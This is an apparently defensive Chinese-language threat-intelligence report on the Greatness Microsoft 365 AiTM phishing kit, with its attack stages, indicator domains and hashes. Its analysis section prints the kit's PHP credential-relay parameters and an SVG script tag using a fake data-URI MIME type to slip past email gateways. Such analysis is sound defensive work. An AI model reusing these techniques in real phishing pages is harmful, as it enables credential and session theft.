# [事件] Greatness 面向 Microsoft 365 的 API 代理与模糊文档诱饵 AiTM 钓鱼套件

* **攻击类型**：Web 凭据钓鱼（PhaaS 钓鱼即服务 + API 实时中间人代理 AiTM 绕过 MFA + 模糊 Office 文档诱饵 + `Autograb` 邮箱预填与企业品牌动态克隆）
* **活跃时间与地区**：2022 年中至 2026 年（至少自 2022 年中开始运营，VirusTotal 附件样本量于 2022 年 12 月与 2023 年 3 月出现显著峰值，Cisco Talos 于 2023-05-10 首次公开披露；Push Security 于 2026 年活跃 M365 PhaaS 态势追踪中仍将其列为在野活跃套件，同步追踪同生态的 `FlowerStorm` / `SCGX02` / `Kali365`） · 主要波及 **美国（占比超过 50%，分布地图峰值达 0.546）**、**英国**、**澳大利亚**、**南非** 与 **加拿大**；受影响最严重行业依次为 **制造业**、**医疗健康**、**科技** 与 **房地产** · **定量指标**：Cisco Talos 监测的 VirusTotal 附件样本高峰为 2022 年 12 月约 **163 份** 与 2023 年 3 月约 **81 份**（2022 年 11 月约 33 份、2023 年 1 月约 8 份、2 月约 6 份、4 月约 4 份）；Push Security 追踪同类 M365 AiTM 生态（`FlowerStorm`）的域名演进在 2026 年截至 8 月 `.de` 占比达 **79.7%**（`.com` 9.7%、`.com.de` 3.4%、`workers.dev` 1.7%）。
* **涉事软件与样本**：
  * **核心 PhaaS 套件与架构组件**：**Greatness**（包含三大组件：代理商部署的 Phishing Kit 含管理后台、Greatness Service API 核心服务接口、Telegram 机器人或邮箱外传通道）；Push Security 2026 年追踪报告将其归类于活跃 M365 `AiTM / Replica page / Device code phishing` 套件谱系，同态势追踪的关联/平行套件包括 **FlowerStorm**（衍生自 `Rockstar 2FA` / `DadSec`，2026 年挂牌 **`Quantum Panel v4.0 by @SCGX02`**）与 **Kali365**（设备码钓鱼框架）。
  * **诱饵伪装主题**：高仿企业在线共享 **Microsoft Word / Excel / PowerPoint** 模糊预览文档 + **Microsoft 365** 定制化组织登录页（自动抓取受害者所在组织的真实企业 Logo 与登录页背景图）。
  * **相关关联域名与基础设施（Push Security 追踪 FlowerStorm / SCGX02 / Kali365 样本）**：`scgx02[.]org`、`kali365[.]xyz`、`mainscgx02[.]com`、`letsrockscgx02[.]net`、`tokenscgx02[.]com`、`tokenscgx02[.]net`、`trusteddigitalbase[.]de`、`sharpbranding[.]de`、`operationalefficiencyhub[.]de`、`kgo-gmbh.motoshopsyamaha[.]com/j5rVL/`、`lvr0dtxic5.motoshopsyamaha[.]com/l/TZNUl-xDH50`、`partscon[.]chaptersofpeace[.]de/Za7BY/`、`mircosoftteam[.]retentionreliably[.]de/RIXkP/`、`mutlispefrance[.]efficiencyworks[.]de/VcqTD/`。
  * **关联本地归档 Web 钓鱼实样**：`closure form.svg`（`SVG-FakeMIME-OpenRedirect-Phish`，首次捕获 `2025-10-20`，`1,071` 字节），借助越南站点 SSO 开放重定向 **`hxxps://mobilead[.]vn/sso/s?url=...`** 跳板至智利被黑站点 **`hxxps://cmdesmeralda[.]cl/wurycmz/1fchnwb/imn1uwl/l/l/#D`**，完整 SHA-256：`ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5`（[样本总库路径](file:///c:/my_huawei/端安全检测智能体/样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67b4c0.svg)）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：共享企业文档邮件投递 HTML 附件或钓鱼链接

* **行为序列与强迫交互**：
  1. 攻击者通过 Greatness 管理后台内置的「恶意附件与链接生成器（Attachment & Link Builder）」勾选目标伪装形式，批量生成 HTML 附件或外链。
  2. 攻击者向美、英、澳、南非、加等国企业员工（尤其制造业、医疗健康与科技公司）投递商务钓鱼邮件，以「在线共享文档」为幌子诱使受害者双击打开随附的 `.html` 附件（或在同类衍生投递中如本地实样 `closure form.svg` 打开伪装商务表单附件）。
* **真实诱骗原话 / 界面文案**：原文未披露钓鱼邮件正文具体话术（Cisco Talos 报告说明邮件以「共享文档（shared document）」为借口诱导打开 HTML 附件；关联本地实样文件名使用 `"closure form.svg"` 作为业务表单诱饵）。

![阶段 1 实景（报告原图）：Cisco Talos 统计的 Greatness 钓鱼附件样本在 VirusTotal 的月度投递趋势，2022 年 12 月与 2023 年 3 月出现高峰](../../assets/report_screenshots/p2_cred/blog-talosintelligence-c-ec241135e0_c125ebdd.png)

![阶段 1 实景（报告原图）：Cisco Talos 统计的 Greatness 受害组织全球分布图，美国目标占比超过 50%](../../assets/report_screenshots/p2_cred/blog-talosintelligence-c-ec241135e0_938f9d13.png)

#### 阶段 2：浏览器打开本地附件加载模糊 Office 文档与加载旋转圈诱饵

* **行为序列与强迫交互**：
  1. 受害者在本地浏览器打开 HTML 附件后，页面执行一段经过混淆的 JavaScript 代码，向攻击者部署的代理商钓鱼套件（Phishing Kit）服务器发起连接并拉取钓鱼页面代码，在当前浏览器窗口直接渲染。
  2. 屏幕首先展示一张经过模糊处理的 **Microsoft Word、Excel 或 PowerPoint 在线文档背景图**，画面中央伴随一个持续旋转的加载动画（spinning wheel），制造「受保护文档正在解密加载」的视觉假象。
  3. 同步地，后端服务 API 会先校验代理商 API Key 合法性并执行 **IP 地址过滤（IP Filtering）**，拦截安全扫描器与非目标地区 IP 的访问请求。
* **真实诱骗原话 / 界面文案**：

> **【同类 Web 脱机文档附件诱饵参照界面文案（本地实拍参照 `a7184bef3952`）】**
> * `"Secure Document Viewer"` / `"Click here to view document"` / `"(Mobile device detected)"` / `"Protected content - Do not distribute"`（注：此为同类脱机文档跳板参照页呈现的「安全文档查看器 / 点击此处查看文档 / 受保护内容请勿分发」典型前置诱饵文案；Cisco Talos 披露的 Greatness 原生流程则直接以模糊 Office 文档叠加旋转加载圈过渡至登录框）

![阶段 2 实景（本机实拍 · 同类 Web 脱机文档诱饵界面参照）：脱机文档跳板页面展示 Secure Document Viewer 虚线卡片与蓝色 Click here to view document 按钮](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 3：跳转定制化企业 M365 登录页（`Autograb` 预填邮箱 + 提取企业 Logo）

* **行为序列与强迫交互**：
  1. 短暂的模糊文档加载动画结束后，页面顺势重定向至高仿 **Microsoft 365 登录表单**。
  2. 借助生成器配置的 **`Autograb` 功能**，登录框已提前自动填入受害者的真实企业邮箱地址；同时，套件从受害者所属组织真实的 Microsoft 365 登录页动态提取并渲染 **该公司专属品牌 Logo 与背景图**，大幅消除员工戒心，迫使受害者输入 M365 登录密码。
* **真实诱骗原话 / 界面文案**：

> **【同类 M365 风格文档口令验证参照界面文案（本地实拍参照 `8f04100e8545`）】**
> * `"Enter password"` / `"This is a secured Document. Login to Access Document!"` / `"Password"` / `"Download"` / `"Terms of use"` / `"Privacy & cookies"`（注：此为同类受保护文档口令验证模态框参照，展示预填邮箱后要求输入密码解锁文档的经典话术；Greatness 实战页面则动态拉取目标组织真实 M365 Logo 与背景图并提示输入账户密码）

![阶段 3 实景（本机实拍 · 同类 M365 风格文档口令验证模态框参照）：预填企业邮箱后弹出 Enter password 提示与 Password 输入框，底部附微软风格 Terms of use 与 Privacy & cookies 链接](../../assets/samples/web/8f04100e8545_offline_browser.png)

#### 阶段 4：后端 API 实时 AiTM 中继微软认证与动态 MFA 挑战

* **行为序列与强迫交互**：
  1. 受害者提交密码后，部署在代理商服务器上的钓鱼套件将凭据转发给 **Greatness Service API**，后者在后台以受害者身份实时连接真实 **Microsoft 365 认证系统** 发起登录，从而实施标准的「中间人（AiTM）」代理攻击。
  2. 若受害者账号启用了多因素认证（MFA），Service API 会实时读取真实微软认证页返回的具体 MFA 验证方式（包括 **短信验证码、语音电话验证码或 Microsoft Authenticator 推送通知**），并将对应步骤页面指示回传给钓鱼套件，由前端页面按真实流程提示受害者完成二次验证输入或批准推送。
* **真实诱骗原话 / 界面文案**：原文未披露 MFA 验证页的逐字文本（Cisco Talos 说明前端会根据微软真实验证返回实时呈现短信码、语音码或推送通知认证提示）。

#### 阶段 5：会话 Cookie 捕获与 Telegram 机器人毫秒级回传接管

* **行为序列与强迫交互**：
  1. 受害者完成 MFA 校验后，Greatness Service API 在后台替攻击者走完微软登录流程，直接捕获并提取已经过 MFA 授权的 **有效认证会话 Cookie（Authenticated Session Cookies）** 与明文密码。
  2. 钓鱼套件在本地管理后台（Admin Panel）落盘保存战果的同时，通过集成的 **Telegram Bot（或配置邮箱）** 将刚截取的有效会话 Cookie 即时推送给攻击者，确保攻击者能够在会话超时失效前抢先导入 Cookie，无需二次触发 MFA 即可直接接管受害者企业邮箱与 Microsoft 365 云端资产。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（Cisco Talos 指出认证通过后服务端直接在后台采集 Cookie 并经 Telegram Bot 通知代理商）。

---

### 真实样本静态逆向与代码对抗特征

* **Greatness PhaaS 三段式代理架构与生成器参数（Cisco Talos 披露）**：
  * **组件分离设计**：受害者浏览器仅直接连接代理商自控服务器上的 **Phishing Kit**；核心认证代理逻辑、API Key 鉴权与 IP 过滤均封装在服务方掌控的 **Greatness Service API** 内部。代理商必须在管理面板 `config` 页面填入有效 API Key，否则钓鱼页将拒绝加载并提示 API Key 无效。
  * **附件生成器选项**：管理后台提供标准化生成参数，包括 `Autograb`（向目标登录页预填受害者邮箱）与 `Background`（选择模糊化 Microsoft Word / Excel / PowerPoint 在线文档底图）。
* **活跃 M365 PhaaS 生态通信协议与反自动化演进（Push Security 追踪补充）**：
  * **抗扫描门控演进**：2024 年至 2026 年中主流 M365 AiTM 套件（以同生态活跃的 `FlowerStorm` 为代表）广泛采用 Cloudflare Turnstile 阻挡自动化扫描；自 2026 年夏季起，大量转向自研假 CAPTCHA 验证门控（Custom Fake CAPTCHA）。
  * **后端 PHP 中继协议原语**：以 POST 请求向后端 PHP 文件（早期为 `/google.php`，后续路径随机化）逐阶段中继状态与加密凭据：
    * `do=user-check`（初始化握手）
    * `do=check&email=<email>`（查询目标邮箱账号类型及目标租户品牌 Logo/背景）
    * `do=login&user=<email>&pass=<base64(password)>`（Base64 编码提交密码）
    * `do=verify&email=&key=&tp=&userInput=<base64(code)>`（提交二次验证码）
    * `do=checkVerify&token=&user=&service=&tp=&key=`（轮询认证状态）
  * **域名生成算法（DGA）与短路径模式**：落地 URL 常采用 5 位大小写混合字母数字短路径（如 `/4ap74/`、`/KACn8/`、`/UwYcv/`）；2026 年大量 `.de` 域名采用 2 至 4 个英文词典单词拼接生成（如 `trusteddigitalbase[.]de`、`operationalefficiencyhub[.]de`），并与 `Kali365` 设备码钓鱼基础设施存在域名复用意向。
* **关联本地归档实样 `closure form.svg`（`ce52c113`）静态逆向特征**：
  * **文件基础属性**：仅 `1,071` 字节纯文本（`printable_ratio=1.0`），通过大量全透明矢量元素伪装合法矢量图结构以干扰静态分类统计：`linearGradient`、`rect opacity="0"`、`circle fill="transparent"`、`polygon fill="rgba(0,0,0,0)"`、`g opacity="0"`。
  * **伪造随机 MIME 数据 URI 与双层 Base64 宏注入**：
    * SVG 内部利用浏览器对 `<script>` 标签中 `data:` URI 伪造 MIME 类型的宽容解析特性，绕过仅匹配 `data:text/javascript` 的邮件网关规则：
      ```xml
      <script type="text/javascript" xlink:href="data:parasol9350/lawmaker5448;base64,...">
      ```
    * 首层 Base64 解码后露出跳转逻辑 `window.location.href = atob("aHR0...") + feather8479`，其中 `feather8479 = '##BASE64_MAIL3##'` 为群发引擎动态填入受害者 Base64 邮箱的宏占位符；二层解码直指越南站点 SSO 开放重定向链 `hxxps://mobilead[.]vn/sso/s?url=https%3A%2F%2Fcmdesmeralda%2Ecl%2Fwurycmz%2F1fchnwb%2Fimn1uwl%2Fl%2Fl%2F%23D`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [New phishing-as-a-service tool “Greatness” already seen in the wild - Cisco Talos](https://blog.talosintelligence.com/new-phishing-as-a-service-tool-greatness-already-seen-in-the-wild)
  * [FlowerStorm & Active PhaaS Landscape (Greatness tracking) - Push Security](https://pushsecurity.com/threat-intelligence/flowerstorm)
* **真实下载样本（关联归档 Web SVG 实样）**：
  * MalwareBazaar 来源档案：[https://bazaar.abuse.ch/sample/ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5/](https://bazaar.abuse.ch/sample/ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5/)
  * 完整 SHA-256：`ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5`
  * 本地样本总库归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67_ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67b4c0.svg`
